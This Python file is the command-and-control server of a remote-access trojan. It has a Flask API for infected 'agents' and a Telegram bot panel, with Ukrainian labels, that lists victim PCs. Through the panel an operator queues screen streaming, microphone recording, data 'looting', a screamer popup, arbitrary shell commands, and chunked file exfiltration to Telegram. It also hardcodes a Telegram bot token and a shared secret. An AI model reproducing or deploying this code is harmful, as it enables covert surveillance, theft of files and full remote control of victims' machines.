import os, time, uuid, json, threading, base64, io
from flask import Flask, request, jsonify
import telebot
from telebot import types

app = Flask(__name__)
TOKEN = "super-secret-123"

AGENTS = {}
STREAMS = {}
LOCK = threading.Lock()

BOT_TOKEN = "9035076175:AAELewbggE44sq9-YSlWSkxMU3GQcX4OM9o"
ADMIN_ID = 1808166954 
bot = telebot.TeleBot(BOT_TOKEN)

DL_STATE = {}

def is_admin(msg):
    return msg.from_user.id == ADMIN_ID

def auth(req):
    return req.headers.get("X-Token") == TOKEN or req.args.get("token") == TOKEN

# --- FLASK API ДЛЯ АГЕНТІВ ---
@app.route("/api/register", methods=["POST"])
def register():
    if not auth(request): return "", 401
    body = request.get_json(force=True)
    aid = body.get("id") or uuid.uuid4().hex
    with LOCK:
        AGENTS[aid] = {"last": time.time(), "info": body, "queue": [], "results": []}
    return jsonify({"id": aid})

@app.route("/api/beat", methods=["POST"])
def beat():
    if not auth(request): return "", 401
    aid = request.args.get("id")
    with LOCK:
        a = AGENTS.get(aid)
        if not a: return jsonify({"cmd": None})
        a["last"] = time.time()
        cmds = a["queue"][:]
        a["queue"].clear()
    return jsonify({"cmd": cmds})

@app.route("/api/result", methods=["POST"])
def result():
    if not auth(request): return "", 401
    aid = request.args.get("id")
    body = request.get_json(force=True)
    with LOCK:
        a = AGENTS.get(aid)
        if a: a["results"].append({"ts": time.time(), "data": body})
    return jsonify({"ok": True})

@app.route("/api/push", methods=["POST"])
def push():
    if not auth(request): return "", 401
    body = request.get_json(force=True)
    with LOCK:
        if body["id"] in AGENTS: AGENTS[body["id"]]["queue"].append(body["cmd"])
    return jsonify({"ok": True})

@app.route("/api/list", methods=["GET"])
def lst():
    if not auth(request): return "", 401
    with LOCK:
        return jsonify({k: {"last": v["last"], "info": v["info"]} for k, v in AGENTS.items()})

@app.route("/api/results/<aid>", methods=["GET"])
def getres(aid):
    if not auth(request): return "", 401
    with LOCK:
        a = AGENTS.get(aid)
        if not a: return jsonify([])
        res = a["results"][:]
        a["results"].clear()
        return jsonify(res)

@app.route("/api/stream/<aid>", methods=["POST"])
def push_stream(aid):
    if not auth(request): return "", 401
    body = request.get_json(force=True)
    stype = body.get("type", "screen")
    with LOCK:
        if aid not in STREAMS: STREAMS[aid] = {}
        STREAMS[aid][stype] = body.get("img")
    return jsonify({"ok": True})

@app.route("/api/stream/<aid>", methods=["GET"])
def get_stream(aid):
    if not auth(request): return "", 401
    stype = request.args.get("type", "screen")
    with LOCK:
        return jsonify({"img": STREAMS.get(aid, {}).get(stype)})

@app.route("/")
def index(): return "Panel is running!"

# --- ЛОГІКА БОТА ---
@bot.message_handler(commands=['start'])
def start(message):
    if not is_admin(message): return
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.add("📋 Список ПК", "🔄 Оновити")
    bot.send_message(message.chat.id, "Сутенер на зв'язку. Обирай дію:", reply_markup=markup)

@bot.message_handler(func=lambda msg: msg.text in ["📋 Список ПК", "🔄 Оновити"])
def list_agents(message):
    if not is_admin(message): return
    try:
        with LOCK:
            agents = {k: {"last": v["last"], "info": v["info"]} for k, v in AGENTS.items()}
        if not agents:
            bot.send_message(message.chat.id, "Нікого немає на зв'язку.")
            return
        markup = types.InlineKeyboardMarkup()
        for aid, a in agents.items():
            info = a.get("info", {})
            host = info.get("host", "?")
            user = info.get("user", "?")
            markup.add(types.InlineKeyboardButton(f"🟢 {host} / {user}", callback_data=f"agent_{aid}"))
        bot.send_message(message.chat.id, f"Знайдено {len(agents)} агентів:", reply_markup=markup)
    except Exception as e:
        bot.send_message(message.chat.id, f"Помилка: {e}")

@bot.callback_query_handler(func=lambda call: call.data.startswith("agent_"))
def agent_menu(call):
    if call.from_user.id != ADMIN_ID: return
    aid = call.data.split("_")[1]
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🖥 Екран", callback_data=f"scr_{aid}"), types.InlineKeyboardButton("🎤 Мікрофон", callback_data=f"mic_{aid}"))
    markup.add(types.InlineKeyboardButton("📦 Злити дані", callback_data=f"loot_{aid}"), types.InlineKeyboardButton("💀 Скрімер", callback_data=f"scream_{aid}"))
    markup.add(types.InlineKeyboardButton("💻 Shell", callback_data=f"sh_{aid}"))
    bot.edit_message_text(f"Агент {aid[:8]}... Обери дію:", call.message.chat.id, call.message.message_id, reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith(("scr_", "mic_", "loot_", "sh_", "scream_")))
def action_handler(call):
    if call.from_user.id != ADMIN_ID: return
    parts = call.data.split("_")
    action = parts[0]
    aid = parts[1]
    
    if action == "sh":
        bot.send_message(call.message.chat.id, "Введи shell-команду:")
        bot.register_next_step_handler(call.message, lambda msg: send_shell(msg, aid))
        return
    
    cmd_map = {"scr": "screen_stream:", "mic": "mic:", "loot": "loot:", "scream": "popup:"}
    cmd = cmd_map.get(action, "")
    
    try:
        with LOCK:
            if aid in AGENTS: AGENTS[aid]["queue"].append(cmd)
        bot.answer_callback_query(call.id, "Команду відправлено.")
        if action == "scr":
            threading.Thread(target=send_stream, args=(aid,), daemon=True).start()
    except Exception as e:
        bot.answer_callback_query(call.id, f"Помилка: {e}")

def send_shell(message, aid):
    if message.from_user.id != ADMIN_ID: return
    cmd = f"shell:{message.text}"
    try:
        with LOCK:
            if aid in AGENTS: AGENTS[aid]["queue"].append(cmd)
        bot.send_message(message.chat.id, "Shell-команду відправлено.")
    except Exception as e:
        bot.send_message(message.chat.id, f"Помилка: {e}")

# --- ФОНОВІ ПОТОКИ ---
def result_poller():
    while True:
        with LOCK:
            agents = list(AGENTS.keys())
        for aid in agents:
            with LOCK:
                a = AGENTS.get(aid)
                if not a: continue
                res = a["results"][:]
                a["results"].clear()
            
            for entry in res:
                for item in entry.get("data", []):
                    data = item.get("res", {})
                    cmd = item.get("cmd", "")
                    
                    if "out" in data:
                        bot.send_message(ADMIN_ID, f"`{cmd}`\n{data['out']}", parse_mode="Markdown")
                    elif "img" in data:
                        try: bot.send_photo(ADMIN_ID, base64.b64decode(data["img"]))
                        except: pass
                    elif "file" in data:
                        try: bot.send_document(ADMIN_ID, base64.b64decode(data["file"]), visible_file_name=data.get("name", "file.bin"))
                        except: pass
                    elif "audio" in data:
                        try: bot.send_audio(ADMIN_ID, base64.b64decode(data["audio"]), visible_file_name="mic.wav")
                        except: pass
                    elif "saved" in data:
                        path = data["saved"]
                        bot.send_message(ADMIN_ID, f"⏳ Збираю та скачую файл: {path}")
                        with LOCK: AGENTS[aid]["queue"].append(f"dl:{path}")
                    elif "dl_start" in data:
                        name = data.get("name", "file.bin")
                        size = data.get("size", 0)
                        path = cmd.replace("dl:", "").strip()
                        DL_STATE[aid] = {"name": name, "size": size, "path": path, "buffer": b"", "offset": 0}
                        with LOCK: AGENTS[aid]["queue"].append(f"dl_chunk:{path}|0|{min(1024*1024*5, size)}")
                    elif "chunk" in data:
                        state = DL_STATE.get(aid)
                        if state:
                            chunk = base64.b64decode(data["chunk"])
                            state["buffer"] += chunk
                            state["offset"] += len(chunk)
                            if state["offset"] >= state["size"]:
                                bot.send_document(ADMIN_ID, state["buffer"], visible_file_name=state["name"])
                                del DL_STATE[aid]
                            else:
                                with LOCK: AGENTS[aid]["queue"].append(f"dl_chunk:{state['path']}|{state['offset']}|{min(1024*1024*5, state['size']-state['offset'])}")
        time.sleep(2)

def send_stream(aid):
    with LOCK: AGENTS[aid]["queue"].append("screen_stream:")
    for _ in range(5): # Шлемо 5 скріншотів поспіль
        time.sleep(2)
        with LOCK:
            b64 = STREAMS.get(aid, {}).get("screen")
        if b64:
            try: bot.send_photo(ADMIN_ID, base64.b64decode(b64), disable_notification=True)
            except: pass
    with LOCK: AGENTS[aid]["queue"].append("stream_stop:")

threading.Thread(target=result_poller, daemon=True).start()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
